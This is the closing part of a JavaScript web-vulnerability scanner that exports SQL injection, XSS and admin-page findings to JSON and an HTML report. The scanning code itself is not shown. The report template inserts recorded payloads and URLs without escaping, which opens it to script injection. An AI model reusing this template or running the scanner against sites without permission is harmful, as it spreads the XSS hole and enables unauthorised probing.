                    total: this.vulnerabilities.length,
                    sqlInjections: this.vulnerabilities.filter(
                        v => v.type === "SQL Injection"
                    ).length,
                    xss: this.vulnerabilities.filter(v =>
                        v.type.includes("XSS")
                    ).length,
                    scanDate: new Date().toISOString()
                },
                vulnerabilities: this.vulnerabilities.sort((a, b) => {
                    const severityOrder = { HIGH: 3, MEDIUM: 2, LOW: 1 };
                    return (
                        severityOrder[b.severity] - severityOrder[a.severity]
                    );
                })
            };
            fs.writeFileSync(vulnFilename, JSON.stringify(vulnReport, null, 2));
            console.log(
                `\x1b[31m🚨 Vulnerabilities exported to ${vulnFilename}\x1b[0m`
            );
        }

        if (this.adminPages.length > 0) {
            const adminFilename = `admin-pages-${timestamp}.json`;
            fs.writeFileSync(
                adminFilename,
                JSON.stringify(
                    {
                        total: this.adminPages.length,
                        pages: this.adminPages.sort(
                            (a, b) => b.confidence - a.confidence
                        )
                    },
                    null,
                    2
                )
            );
            console.log(
                `\x1b[31m🔐 Admin pages exported to ${adminFilename}\x1b[0m`
            );
        }

        console.log(`\x1b[32m✅ Logs saved to deep-search.log\x1b[0m\n`);

        this.generateHTMLReport(timestamp);
    }

    generateHTMLReport(timestamp) {
        const html = `
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Scan Report</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #1a1a2e; color: #eee; padding: 20px; }
        .container { max-width: 1200px; margin: 0 auto; }
        h1 { color: #00adb5; text-align: center; margin-bottom: 30px; font-size: 2.5em; }
        .summary { background: #16213e; padding: 20px; border-radius: 10px; margin-bottom: 30px; border-left: 5px solid #00adb5; }
        .summary h2 { color: #00adb5; margin-bottom: 15px; }
        .stat { display: inline-block; margin: 10px 20px 10px 0; }
        .stat-label { color: #aaa; font-size: 0.9em; }
        .stat-value { font-size: 1.5em; font-weight: bold; color: #00adb5; }
        .section { background: #16213e; padding: 20px; border-radius: 10px; margin-bottom: 20px; }
        .section h2 { color: #f39c12; margin-bottom: 15px; border-bottom: 2px solid #f39c12; padding-bottom: 10px; }
        .vuln-item { background: #0f1626; padding: 15px; margin: 10px 0; border-radius: 5px; border-left: 4px solid #e74c3c; }
        .vuln-high { border-left-color: #e74c3c; }
        .vuln-medium { border-left-color: #f39c12; }
        .vuln-low { border-left-color: #3498db; }
        .admin-item { background: #0f1626; padding: 15px; margin: 10px 0; border-radius: 5px; border-left: 4px solid #9b59b6; }
        .badge { display: inline-block; padding: 5px 10px; border-radius: 3px; font-size: 0.8em; margin: 5px 5px 5px 0; }
        .badge-high { background: #e74c3c; }
        .badge-medium { background: #f39c12; }
        .badge-low { background: #3498db; }
        .confidence { color: #00adb5; font-weight: bold; }
        .timestamp { color: #7f8c8d; font-size: 0.9em; }
        .no-findings { text-align: center; padding: 40px; color: #27ae60; font-size: 1.2em; }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔍 Security Scan Report</h1>
        
        <div class="summary">
            <h2>📊 Scan Summary</h2>
            <div class="stat">
                <div class="stat-label">URLs Visited</div>
                <div class="stat-value">${this.stats.urlsVisited}</div>
            </div>
            <div class="stat">
                <div class="stat-label">Vulnerabilities</div>
                <div class="stat-value" style="color: ${
                    this.stats.vulnerabilitiesFound > 0 ? "#e74c3c" : "#27ae60"
                }">${this.stats.vulnerabilitiesFound}</div>
            </div>
            <div class="stat">
                <div class="stat-label">Admin Pages</div>
                <div class="stat-value">${this.stats.adminPagesFound}</div>
            </div>
            <div class="stat">
                <div class="stat-label">Forms Scanned</div>
                <div class="stat-value">${this.stats.formsScanned}</div>
            </div>
            <p class="timestamp">Scan completed: ${new Date().toLocaleString()}</p>
        </div>

        ${
            this.vulnerabilities.length > 0
                ? `
        <div class="section">
            <h2>🚨 Vulnerabilities Found</h2>
            ${this.vulnerabilities
                .map(
                    v => `
                <div class="vuln-item vuln-${v.severity.toLowerCase()}">
                    <span class="badge badge-${v.severity.toLowerCase()}">${
                        v.severity
                    }</span>
                    <span class="badge">${v.type}</span>
                    <h3>${v.url}</h3>
                    <p><strong>Form:</strong> ${v.formAction}</p>
                    <p><strong>Payload:</strong> <code>${v.payload}</code></p>
                    <p><strong>Evidence:</strong> ${v.evidence}</p>
                    <p>${v.description}</p>
                </div>
            `
                )
                .join("")}
        </div>
        `
                : '<div class="section"><div class="no-findings">✅ No vulnerabilities found!</div></div>'
        }

        ${
            this.adminPages.length > 0
                ? `
        <div class="section">
            <h2>🔐 Admin Pages Discovered</h2>
            ${this.adminPages
                .slice(0, 20)
                .map(
                    a => `
                <div class="admin-item">
                    <h3>${a.url}</h3>
                    <p><span class="confidence">Confidence: ${
                        a.confidence
                    }%</span> | Status: ${a.statusCode}</p>
                    <p><strong>Indicators:</strong></p>
                    <ul>
                        ${a.indicators.map(i => `<li>${i}</li>`).join("")}
                    </ul>
                </div>
            `
                )
                .join("")}
        </div>
        `
                : ""
        }
    </div>
</body>
</html>
    `;

        const reportFilename = `security-report-${timestamp}.html`;
        fs.writeFileSync(reportFilename, html);
        console.log(
            `\x1b[36m📄 HTML report generated: ${reportFilename}\x1b[0m`
        );
    }

    stop() {
        this.running = false;
        this.log("Search stopped by user", "warning");
    }
}

async function main() {
    const searcher = new DeepSearch();

    process.on("SIGINT", () => {
        console.log("\n\n\x1b[33m⚠️  Stopping search...\x1b[0m\n");
        searcher.stop();
        setTimeout(() => {
            searcher.showPanel();
            searcher.displayResults();
            searcher.exportResults();
            process.exit(0);
        }, 1000);
    });

    await searcher.start();
}

if (require.main === module) {
    main().catch(console.error);
}

module.exports = DeepSearch;
